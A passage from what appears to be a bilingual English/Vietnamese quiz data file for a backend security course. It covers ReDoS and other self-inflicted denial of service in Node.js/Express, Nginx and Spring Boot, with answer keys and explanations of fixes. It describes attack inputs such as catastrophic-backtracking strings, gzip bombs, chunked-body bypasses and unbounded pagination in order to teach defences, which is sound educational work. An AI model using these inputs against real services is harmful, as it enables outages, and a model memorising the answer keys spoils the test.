chuỗi không khớp cỡ ~30 ký tự (\"aaa...!\") trên V8, ghim luồng Event Loop duy nhất của Node lên 100% CPU. (2) Bọc regex.test() đồng bộ vào Promise.race + setTimeout(100) KHÔNG BAO GIỜ ngắt được nó, vì callback của timer nằm chờ ngay trên chính Event Loop đang bị treo đó! (Muốn cưỡng chế timeout cho regex không tin cậy ở Node phải tách sang worker_threads có worker.terminate() — tốt hơn nhiều là sửa ngay regex.) (3) Chuyển sang Spring Boot KHÔNG tự động hết ReDoS: java.util.regex.Pattern CŨNG là NFA quay lui, còn nhóm luồng mặc định của Tomcat có giới hạn (mặc định 200 luồng), nên chỉ vài trăm request bé xíu là chiếm hết luồng làm tê liệt cả service. Cách vá đúng: chặn độ dài chuỗi TRƯỚC khi chạy regex (str.length <= max / @Size), viết lại thành regex tuyến tính không lồng nhau mơ hồ (^[a-zA-Z0-9]+$, hoặc lượng từ chiếm hữu ++ bên Java như ^([a-zA-Z0-9]++)+$ — khớp xong khoá chặt không cho quay lui), hoặc dùng bộ máy tuyến tính (re2 ở Node — lưu ý không hỗ trợ backreference/lookaround — hay re2j ở Java, duyệt tuyến tính không quay lui như DFA). A là bẫy hấp dẫn nhất với dev Node.js tưởng Promise.race huỷ được hàm CPU đồng bộ. C nói sai khi cho rằng Pattern của Java là DFA tuyến tính (máy trạng thái duyệt một lượt không quay lui) và Tomcat tạo luồng vô hạn. D hiểu sai hàm mũ: chỉ ~30 byte (không cần 10 KB) đã đủ treo máy, và dù rate limit 60 req/phút thì mỗi giây 1 request vẫn đóng băng server!"
          },
          {
            "question": "An Express + Nginx deployment sets Nginx client_max_body_size 1m, enables express.json({ limit: '50mb' }) globally (for one route that accepts Base64 images), checks Number(req.headers['content-length']) > 65536 in middleware, and runs prisma.order.findMany({ take: Number(req.query.limit) }) on GET /api/orders?limit=20. Meanwhile, a Spring Boot 3 service sets server.tomcat.max-http-form-post-size=64KB expecting it to cap JSON @RequestBody payloads. Which diagnosis is ACCURATE?|||Một hệ thống Express + Nginx đặt client_max_body_size 1m ở Nginx, bật express.json({ limit: '50mb' }) toàn cục (vì có một tuyến nhận ảnh Base64), kiểm Number(req.headers['content-length']) > 65536 trong middleware, và chạy prisma.order.findMany({ take: Number(req.query.limit) }) ở GET /api/orders?limit=20. Song song, service Spring Boot 3 đặt server.tomcat.max-http-form-post-size=64KB với kỳ vọng giới hạn thân JSON @RequestBody. Chẩn đoán nào dưới đây CHÍNH XÁC?",
            "options": [
              "Nginx client_max_body_size 1m paired with checking req.headers['content-length'] already blocks both Transfer-Encoding: chunked streams and Content-Encoding: gzip bombs before Express sees them; only ?limit= still needs a server-side cap.|||Nginx client_max_body_size 1m đi cặp bước kiểm req.headers['content-length'] đã chặn cả luồng Transfer-Encoding: chunked lẫn bom nén Content-Encoding: gzip trước khi chạm Express; chỉ còn tham số ?limit= cần ép trần phía server.",
              "Keeping express.json({ limit: '50mb' }) globally is safe because express.json() ignores gzip-compressed request bodies by default, and Spring Boot's server.tomcat.max-http-form-post-size=64KB automatically caps all JSON @RequestBody endpoints.|||Giữ express.json({ limit: '50mb' }) toàn cục vẫn an toàn vì express.json() mặc định bỏ qua thân nén gzip, còn server.tomcat.max-http-form-post-size=64KB bên Spring Boot tự động áp trần 64 KB cho mọi tuyến JSON @RequestBody.",
              "Deeply nested JSON payloads (like 12,000 nested [ ] pairs) are automatically stopped once a JSON body stays under 64 KB, and setting Node's keepAliveTimeout to 5 seconds (below Nginx's 60s upstream keepalive) is the right fix for Slowloris.|||Payload JSON lồng sâu (như 12.000 cặp ngoặc [ ]) tự động bị chặn hễ thân JSON dưới 64 KB, và đặt keepAliveTimeout = 5 giây ở Node.js (thấp hơn 60 giây upstream keepalive của Nginx) là cách chuẩn nhất để chống Slowloris.",
              "Content-Length checks fail on chunked & gzip bombs (CWE-409: ~5 KB inflates 1,000x+ past Nginx's 1 MB cap); set tight global JSON limit (~64kb, inflate: false) + iterative depth check, clamp ?limit= (API4:2023), and cap Spring JSON via OncePerRequestFilter (max-http-form-post-size only caps forms).|||Kiểm Content-Length bị vượt bởi chunked và bom gzip (CWE-409: ~5 KB bung >1.000 lần qua trần 1 MB Nginx); hạ trần JSON toàn cục (~64kb, inflate: false) + chặn độ sâu không đệ quy, ép trần ?limit= (API4:2023), và chặn JSON bên Spring bằng OncePerRequestFilter (max-http-form-post-size chỉ chặn form)."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is right (review Lesson 6.4): this question pulls together every non-ReDoS self-inflicted DoS trap from Lesson 6.4 (CWE-400, CWE-409, OWASP API4:2023). (1) Checking req.headers['content-length'] is trivially bypassed when a client sends Transfer-Encoding: chunked (no Content-Length header at all) OR sends a ~5 KB Content-Encoding: gzip bomb (CWE-409), which slips straight past Nginx's 1 MB wire cap and expands 1,000x+ in RAM because express.json() has inflate: true by default! Fix: keep a tight global cap like express.json({ limit: '64kb', inflate: false }) (or bound decompressed stream bytes returning HTTP 413 + Connection: close), and move large uploads off JSON onto streaming/presigned R2/S3 (Lesson 6.2). (2) A JSON body well under 64 KB (for example, ~12,000 nested [ ] pairs is only ~24 KB) still nests deeply enough to overflow the call stack if your application code traverses it recursively — note that V8's JSON.parse() itself does NOT overflow the stack, only recursive application code (such as custom validators, cloners, or deep-merge helpers) does! Because byte size and nesting depth are two independent limits, enforce a separate iterative nesting-depth check (and Jackson StreamReadConstraints — Jackson's streaming limit capping max JSON nesting depth and token length — in Spring). (3) Unbounded ?limit=999999 is textbook OWASP API4:2023 Unrestricted Resource Consumption — clamp pagination on the server (e.g., 1..100, or spring.data.web.pageable.max-page-size) and set DB statement_timeout. (4) In Spring Boot, server.tomcat.max-http-form-post-size ONLY applies to application/x-www-form-urlencoded form posts, NOT JSON @RequestBody — enforce JSON byte caps with a OncePerRequestFilter. A is the most tempting trap because developers assume Nginx client_max_body_size + Content-Length checks stop oversized requests, forgetting both chunked encoding and post-decompression inflation! B gets both defaults backwards (express.json() DOES inflate gzip by default, and max-http-form-post-size does NOT cap JSON). C is wrong because byte size and nesting depth are two separate limits — capping bodies at 64 KB does NOT stop ~12,000 nested [ ] pairs (~24 KB), so depth must be checked separately — AND C gets Node's keepAliveTimeout backwards (setting Node keepAliveTimeout LOWER than Nginx's 60s upstream keepalive causes intermittent 502 errors — keep Node keepAliveTimeout slightly HIGHER, e.g., 65s, while setting headersTimeout/requestTimeout against Slowloris).|||D đúng (xem lại Bài 6.4): câu này gom đủ mọi cái bẫy tự gây DoS ngoài ReDoS của Bài 6.4 (CWE-400, CWE-409, OWASP API4:2023). (1) Kiểm req.headers['content-length'] bị vượt dễ dàng khi client gửi Transfer-Encoding: chunked (không có header Content-Length) HOẶC gửi bom nén Content-Encoding: gzip nặng ~5 KB (CWE-409), lọt gọn qua trần đường dây 1 MB của Nginx rồi bung phồng hơn 1.000 lần trong RAM vì express.json() mặc định đặt inflate: true! Cách vá: đặt trần toàn cục chặt như express.json({ limit: '64kb', inflate: false }) (hoặc đếm byte luồng giải nén trả HTTP 413 + Connection: close), và chuyển tệp lớn ra khỏi JSON sang upload luồng/presign R2/S3 (Bài 6.2). (2) Một body dưới 64 KB (ví dụ ~12.000 cặp [ ] chỉ khoảng 24 KB) vẫn lồng đủ sâu để làm tràn call stack nếu code ứng dụng duyệt đệ quy — lưu ý bản thân JSON.parse() của V8 không tràn stack, chỉ code đệ quy của ứng dụng (như hàm kiểm tra, sao chép hay gộp đệ quy) mới tràn! Vì kích thước byte và độ sâu lồng nhau là hai giới hạn tách biệt, bạn phải kiểm độ sâu riêng bằng vòng lặp (và cấu hình StreamReadConstraints — bộ giới hạn độ sâu lồng JSON và độ dài chuỗi/số khi đọc luồng của Jackson — bên Spring). (3) ?limit=999999 không trần là ví dụ kinh điển của OWASP API4:2023 Unrestricted Resource Consumption — phải ép trần phân trang phía server (vd 1..100, hay spring.data.web.pageable.max-page-size) và đặt statement_timeout cho CSDL. (4) Bên Spring Boot, server.tomcat.max-http-form-post-size CHỈ chặn form application/x-www-form-urlencoded, KHÔNG chặn JSON @RequestBody — phải chặn JSON bằng OncePerRequestFilter. A là bẫy hấp dẫn nhất vì lập trình viên hay tưởng client_max_body_size của Nginx + kiểm Content-Length đã chặn mọi payload lớn, quên cả luồng chunked lẫn độ phồng sau giải nén! B nói ngược cả hai mặc định (express.json() CÓ tự giải nén gzip, còn max-http-form-post-size KHÔNG chặn JSON). C sai vì độ sâu và kích thước là hai giới hạn khác nhau — chặn thân dưới 64 KB KHÔNG chặn được ~12.000 cặp [ ] (≈ 24 KB), nên vẫn phải kiểm độ sâu riêng — VÀ C đặt ngược keepAliveTimeout của Node (đặt thấp hơn 60s của Nginx gây lỗi 502 chập chờn — phải đặt cao hơn một chút như 65s, còn chống Slowloris dùng headersTimeout/requestTimeout)."
          }
        ]
      },
    },
  ],
};
